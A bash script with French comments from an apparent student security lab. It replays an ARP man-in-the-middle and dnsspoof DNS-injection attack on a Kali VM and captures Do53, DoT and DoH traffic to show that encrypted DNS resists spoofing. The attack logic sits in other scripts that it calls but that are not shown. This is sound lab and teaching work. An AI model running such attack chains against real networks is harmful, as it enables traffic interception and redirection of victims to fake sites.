#!/usr/bin/env bash
# =====================================================================
#  kali_replay_dns.sh  (Personne 4) — a lancer sur la VM Kali, dans lab/
#  Rejoue l'attaque DNS de la Personne 2 (MITM ARP + injection dnsspoof)
#  en nommant la capture selon le mode, pour la comparaison avant/apres.
#  REUTILISE les scripts de la Personne 2 sans les modifier.
#
#    sudo IFACE=eth1 bash personne4/scripts/replay/kali_replay_dns.sh vulnerable
#    sudo IFACE=eth1 bash personne4/scripts/replay/kali_replay_dns.sh secure
#
#  Puis, depuis lab-host : victim_check.sh (do53 en vulnerable ; dot/doh en securise).
#  Arret : voir la derniere ligne affichee.
# =====================================================================
set -euo pipefail
MODE="${1:?usage: kali_replay_dns.sh {vulnerable|secure}}"
IFACE="${IFACE:-eth1}"
LAB="$(cd "$(dirname "$0")/../../.." && pwd)"     # -> lab/
K="$LAB/kali"
OUT="$LAB/personne4/captures"; mkdir -p "$OUT"
PCAP_NAME="dns_${MODE}"

echo "[*] 1/3 MITM ARP (prerequis de l'injection) — script Personne 2"
IFACE="$IFACE" bash "$K/scripts/attack_arp.sh"

echo "[*] 2/3 Capture ($PCAP_NAME.pcap) : Do53 + DoT + DoH"
IFACE="$IFACE" bash "$K/scripts/capture.sh" start "$PCAP_NAME" "port 53 or port 853 or port 443"
# La capture ecrit dans kali/captures ; on copie ensuite vers personne4/captures.

echo "[*] 3/3 Injection DNS (dnsspoof + faux site) — script Personne 2"
IFACE="$IFACE" bash "$K/scripts/attack_dns.sh"

cat <<EOF

[+] Attaque active en mode '$MODE'. Faire maintenant, DEPUIS lab-host :
      bash personne4/scripts/replay/victim_check.sh do53
EOF
[ "$MODE" = "secure" ] && cat <<EOF
      bash personne4/scripts/replay/victim_check.sh dot
      bash personne4/scripts/replay/victim_check.sh doh
    Attendu : do53 -> 172.20.0.66 (le canal clair reste injectable),
              dot/doh -> 172.20.0.50 (l'injection UDP/53 n'affecte pas le canal chiffre).
EOF
cat <<EOF

[+] Pour arreter et restaurer :
      sudo bash "$K/scripts/capture.sh" stop "$PCAP_NAME"
      cp "$K/captures/$PCAP_NAME.pcap" "$OUT/" 2>/dev/null || true
      sudo bash "$K/scripts/restore.sh"
EOF
